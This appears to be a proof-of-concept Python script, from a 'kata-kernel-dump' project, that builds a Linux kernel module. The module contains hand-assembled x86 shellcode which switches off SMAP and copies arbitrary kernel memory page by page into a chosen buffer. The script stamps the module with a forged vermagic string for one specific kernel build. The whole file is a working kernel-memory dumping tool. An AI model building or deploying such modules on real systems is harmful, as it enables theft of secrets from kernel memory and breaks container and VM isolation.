#!/usr/bin/env python3
"""逐页拷贝模块（缺页由 copy_from_kernel_nofault 吞掉，不 oops）
用法: mkdump3.py <src> <size> <dst0> <func_addr> <out.ko>
"""
import struct, sys
sys.path.insert(0, "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc")
from mkko2 import build

def code(src, npages, dst0, func):
    c = b"\x0f\x01\xcb"                          # stac
    for i in range(npages):
        c += b"\x48\xbf" + struct.pack("<Q", dst0 + i * 0x1000)   # mov rdi, dst
        c += b"\x48\xbe" + struct.pack("<Q", src + i * 0x1000)    # mov rsi, src
        c += b"\x48\xba\x00\x10\x00\x00"                      # mov rdx, 0x1000
        c += b"\x48\xb8" + struct.pack("<Q", func)                # mov rax, func
        c += b"\xff\xd0"                                          # call rax
    c += b"\x0f\x01\xca"                          # clac
    c += b"\x31\xc0\xc3"
    return c

if __name__ == "__main__":
    src, ln, dst0, func, out = (int(sys.argv[1], 16), int(sys.argv[2], 0),
                                int(sys.argv[3], 16), int(sys.argv[4], 16), sys.argv[5])
    npages = (ln + 0xFFF) // 0x1000
    c = code(src, npages, dst0, func)
    build(src, b"", out, "6.6.95.bck.4-rc6-amd64 SMP mod_unload modversions ",
          name=("nf%05d" % (npages % 100000)).encode(), code=c)
    print("pages=%d out_size=%#x func=%#x" % (npages, npages * 0x1000, func))
